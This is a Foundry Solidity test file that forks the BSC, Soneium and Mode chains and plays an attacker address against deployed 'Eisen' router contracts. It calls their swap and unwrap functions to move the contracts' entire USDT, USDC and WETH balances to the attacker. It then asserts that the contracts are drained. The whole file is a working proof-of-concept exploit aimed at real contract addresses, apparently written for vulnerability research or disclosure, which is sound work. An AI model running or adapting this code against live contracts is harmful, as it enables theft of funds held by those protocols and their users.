// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IWETH9 is IERC20 { function withdraw(uint256) external; }
interface IEisen {
    function wrapETH(uint256, address) external payable returns (address,address,uint256);
    function unwrapETH(uint256, address, address) external payable returns (address,address,uint256);
    function uniV2SwapExactInput(uint256, address, address[] calldata, address, address) external payable returns (address,address,uint256);
    function uniswapV3SwapExactInput(uint256, bytes calldata, address, address) external payable returns (address,address,uint256);
}

contract EisenForkTest is Test {
    uint256 constant CB = 0x8000000000000000000000000000000000000000000000000000000000000000;
    address constant ATT = address(0xBEEF);
    address constant AT = address(2);

    function test_BSC() public {
        vm.createSelectFork("bsc", 141277078);
        address D = 0xf1afD3bbEeFE61042b2B29F42d65F71ac5bC881e;
        address USDT = 0x55d398326f99059fF775485246999027B3197955;
        address USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
        address WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
        address FAC = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
        uint256 ut = IERC20(USDT).balanceOf(D);
        uint256 uc = IERC20(USDC).balanceOf(D);
        uint256 beforeW = IERC20(WBNB).balanceOf(ATT);
        address[] memory p1 = new address[](3); p1[0]=USDT; p1[1]=FAC; p1[2]=WBNB;
        address[] memory p2 = new address[](3); p2[0]=USDC; p2[1]=FAC; p2[2]=WBNB;
        vm.startPrank(ATT);
        (, , uint256 o1) = IEisen(D).uniV2SwapExactInput(ut, address(0), p1, ATT, AT);
        (, , uint256 o2) = IEisen(D).uniV2SwapExactInput(uc, address(0), p2, ATT, AT);
        vm.stopPrank();
        console2.log("BSC USDT->WBNB", o1);
        console2.log("BSC USDC->WBNB", o2);
        require(IERC20(WBNB).balanceOf(ATT) - beforeW == o1 + o2, "WBNB mismatch");
        require(IERC20(USDT).balanceOf(D)==0 && IERC20(USDC).balanceOf(D)==0, "not drained");
    }

    function test_Soneium() public {
        vm.createSelectFork("soneium", 32503871);
        address D = 0x7E36665858D17FD1CbFd4Fd464d2a3Da49aa3B9d;
        address WETH = 0x4200000000000000000000000000000000000006;
        uint256 bal = IERC20(WETH).balanceOf(D);
        uint256 tb = ATT.balance;
        vm.prank(ATT);
        IEisen(D).unwrapETH(bal, ATT, AT);
        console2.log("Soneium unwrap native", ATT.balance - tb);
        require(ATT.balance - tb == bal, "soneium mismatch");
    }

    function test_Mode() public {
        vm.createSelectFork("mode", 48987453);
        address D = 0x37Cb37b752DBDcd08A872e7dfec256A216C7144C;
        address WETH = 0x4200000000000000000000000000000000000006;
        uint256 bal = IERC20(WETH).balanceOf(D);
        uint256 tb = ATT.balance;
        vm.prank(ATT);
        IEisen(D).unwrapETH(bal, ATT, AT);
        console2.log("Mode unwrap native", ATT.balance - tb);
        require(ATT.balance - tb == bal, "mode mismatch");
    }
}
